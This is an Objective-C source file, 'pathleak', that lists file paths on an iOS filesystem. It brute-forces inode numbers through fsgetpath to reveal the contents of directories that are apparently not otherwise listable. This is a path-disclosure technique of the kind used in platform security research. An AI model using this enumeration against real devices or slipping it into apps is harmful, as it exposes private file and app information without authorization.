//
//  pathleak.m
//  worse_query
//
//  Created by Taj C on 9/2/26.
//

/*
     pathleak - The dumbest arbitrary path enumeration.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "pathleak.h"
#include <sys/fsgetpath.h>
#include <sys/mount.h>
#include <errno.h>
#include <stdlib.h>

// This is just a rewrite of bad_query_list to return an NSString array and run faster
// The way this works is literally just brute-forcing inodes and doing fsgetpath until it gets a matching path, lol.
// Which is still, obviously, dramatically faster than brute-forcing UUIDs.

// It might be possible to derive a sane inode value automagically by just creating a file, doing stat() on it, getting *that* file's inode, then using that for the max_inode count.

NSArray<NSString *> *pathleak(
    NSString *path,
    NSString *baselinePath,
    uint64_t max_inode,
    PathleakProgressHandler progress,
    PathleakDiagnosticHandler diagnostic
) {
    // Sanity checks
    if (path.length == 0 || max_inode < 1) return nil;
    NSString *dir = path;
    while (dir.length > 1 && [dir hasSuffix: @"/"]) { // Trim trailing slash (if present)
        dir = [dir substringToIndex: dir.length - 1];
    }
    
    // Set everything up
    struct statfs sfs;
    if (statfs(dir.fileSystemRepresentation, &sfs) != 0) {
        if (diagnostic) diagnostic([NSString stringWithFormat:@"statfs failed for target directory (errno %d).", errno]);
        return nil;
    }
    struct statfs baselineFS;
    if (baselinePath.length == 0 || statfs(baselinePath.fileSystemRepresentation, &baselineFS) != 0) {
        if (diagnostic) diagnostic([NSString stringWithFormat:@"statfs failed for baseline file (errno %d).", errno]);
        return nil;
    }

    fsid_t fsid = sfs.f_fsid;
    BOOL sameFilesystem = sfs.f_fsid.val[0] == baselineFS.f_fsid.val[0]
        && sfs.f_fsid.val[1] == baselineFS.f_fsid.val[1];
    if (diagnostic) {
        diagnostic([NSString stringWithFormat:
            @"Filesystem comparison: target fsid=%d:%d, baseline fsid=%d:%d, same=%@.",
            sfs.f_fsid.val[0], sfs.f_fsid.val[1],
            baselineFS.f_fsid.val[0], baselineFS.f_fsid.val[1],
            sameFilesystem ? @"yes" : @"no"]);
        diagnostic([NSString stringWithFormat:@"Target filesystem type: %s; baseline filesystem type: %s.",
            sfs.f_fstypename, baselineFS.f_fstypename]);
    }
    // Inode numbers are only meaningful within the filesystem they came from.
    // Scanning the target filesystem with a limit from another filesystem is invalid.
    if (!sameFilesystem) {
        if (diagnostic) diagnostic(@"Baseline and target are on different filesystems; refusing an invalid inode scan.");
        return [NSArray array];
    }
    
    // fsgetpath returns canonical paths on iOS (for example,
    // /private/var/mobile/...), while Foundation may hand us the symlinked
    // spelling (/var/mobile/...). Resolve the filter directory before
    // comparing prefixes so equivalent paths are not all rejected.
    char prefix[PATH_MAX];
    if (realpath(dir.fileSystemRepresentation, prefix) == NULL) {
        if (diagnostic) diagnostic([NSString stringWithFormat:
            @"realpath failed for target directory '%@' (errno %d).",
            dir, errno]);
        return nil;
    }
    size_t prefix_length = strlen(prefix);
    if (diagnostic) {
        diagnostic([NSString stringWithFormat:
            @"Path filter: requested='%@', canonical='%s'.", dir, prefix]);
    }
    if (prefix_length == 1 && prefix[0] == '/') prefix_length = 0;
    
    NSFileManager *files = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *result = [NSMutableArray array];
    char buffer[PATH_MAX];
    
    // Brute-force inodes to their corresponding paths
    // I'd like to make this multithreaded at some point, but I don't think it'll help.
    // Report progress periodically. Keep the interval coarse so diagnostics do not
    // become the bottleneck during very large inode scans.
    const uint64_t progressInterval = 5000000;
    uint64_t fsgetpathSuccesses = 0;
    uint64_t prefixMatches = 0;
    uint64_t directChildMatches = 0;
    uint64_t convertedPaths = 0;
    NSUInteger sampleCount = 0;

    for (uint64_t inode = 1; inode <= max_inode; inode++) {
        if (progress && (inode == 1 || inode % progressInterval == 0 || inode == max_inode)) {
            progress(inode, max_inode);
        }
        ssize_t n = fsgetpath(buffer, sizeof(buffer), &fsid, inode);
        if (n <= 0) continue;
        fsgetpathSuccesses++;
        buffer[(n < (ssize_t)sizeof(buffer)) ? n : (ssize_t)sizeof(buffer) - 1] = '\0';

        if (sampleCount < 5 && diagnostic) {
            diagnostic([NSString stringWithFormat:@"fsgetpath sample %lu (inode %llu): %s",
                (unsigned long)(sampleCount + 1), inode, buffer]);
            sampleCount++;
        }

        if ((size_t)n <= prefix_length) continue;
        if (strncmp(buffer, prefix, prefix_length) != 0) continue;
        prefixMatches++;
        if (buffer[prefix_length] != '/') continue;
        if (strchr(buffer + prefix_length + 1, '/')) continue;
        directChildMatches++;

        NSString *string = [files stringWithFileSystemRepresentation: buffer length: strlen(buffer)];
        if (string) {
            [result addObject: string];
            convertedPaths++;
        }
    }
    if (diagnostic) {
        diagnostic([NSString stringWithFormat:
            @"pathleak counters: fsgetpath successes=%llu, prefix matches=%llu, direct-child matches=%llu, converted candidates=%llu.",
            fsgetpathSuccesses, prefixMatches, directChildMatches, convertedPaths]);
    }
    return result;
}
